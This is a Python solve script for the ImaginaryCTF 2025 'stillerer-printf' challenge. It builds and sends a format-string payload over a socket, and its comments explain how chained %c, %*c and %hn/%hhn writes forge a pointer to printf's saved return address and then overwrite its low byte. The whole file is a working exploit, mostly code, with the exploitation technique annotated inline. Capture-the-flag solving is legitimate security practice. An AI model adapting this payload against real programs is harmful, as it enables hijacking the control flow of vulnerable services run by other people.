#!/usr/bin/env python3
"""One-shot ASCII format-string solver for ImaginaryCTF 2025: stillerer-printf.

Usage: ./solve.py HOST PORT
Example: ./solve.py 127.0.0.1 31337
"""

from __future__ import annotations

import re
import socket
import sys


DECLARED_LENGTH = 452


def build_payload() -> bytes:
    """Construct, rather than paste, the counter arithmetic used by printf."""
    # Consume the register save area and early stack arguments. The subsequent
    # %hn uses the pointer at the next sequential argument.
    walk_to_pointer = b"%c" * (5 + 0x37)

    # The fixed stack relationship makes this output count point at printf's
    # saved return address (modulo 2**16).
    forge_return_slot = b"%64914c%*c" + b"%c" * 10 + b"%hn"

    # The target stack address is 16-byte aligned, so its low byte is ?8.
    # Save that byte, multiply it by 16 using the same field width fifteen
    # times, then add 0x89: (?8 * 16 + 0x89) & 0xff == 0x09.
    normalize_low_byte = b"%c" * 16 + b"%hhn"
    shift_nibble = b"%*97$c" * 15
    overwrite_return_lsb = b"%137c%106$hhn"

    payload = (
        walk_to_pointer
        + forge_return_slot
        + normalize_low_byte
        + shift_nibble
        + overwrite_return_lsb
    )
    assert payload.isascii()
    assert len(payload) == 292
    assert len(payload) < DECLARED_LENGTH < 0x300
    return payload


def recv_until(sock: socket.socket, marker: bytes) -> bytes:
    received = bytearray()
    while marker not in received:
        block = sock.recv(4096)
        if not block:
            raise EOFError(f"connection closed before {marker!r}")
        received.extend(block)
    return bytes(received)


def main() -> None:
    if len(sys.argv) != 3:
        raise SystemExit(f"usage: {sys.argv[0]} HOST PORT")

    host, port = sys.argv[1], int(sys.argv[2])
    payload = build_payload()
    print(f"[*] payload: {len(payload)} ASCII bytes; declared length: {DECLARED_LENGTH}")

    with socket.create_connection((host, port), timeout=10) as sock:
        sock.settimeout(180)
        recv_until(sock, b"Length: ")
        sock.sendall(f"{DECLARED_LENGTH}\n".encode())
        recv_until(sock, b"Payload: ")
        sock.sendall(payload + b"\n")

        # The wrapper forwards many megabytes of child output. Retain only the
        # tail, which contains the 200-run total and the flag/result.
        tail = bytearray()
        while True:
            try:
                block = sock.recv(65536)
            except TimeoutError:
                break
            if not block:
                break
            tail.extend(block)
            del tail[:-8192]

    text = tail.decode(errors="replace")
    match = re.search(r"ictf\{[^}\r\n]+\}", text)
    for line in text.splitlines():
        if line.startswith(("Total:", "CONSISTENT", "NOT CONSISTENT")):
            print(line)
    if match:
        print(match.group(0))
    elif text:
        print(text[-2000:])
    else:
        print("[!] No final response received")


if __name__ == "__main__":
    main()
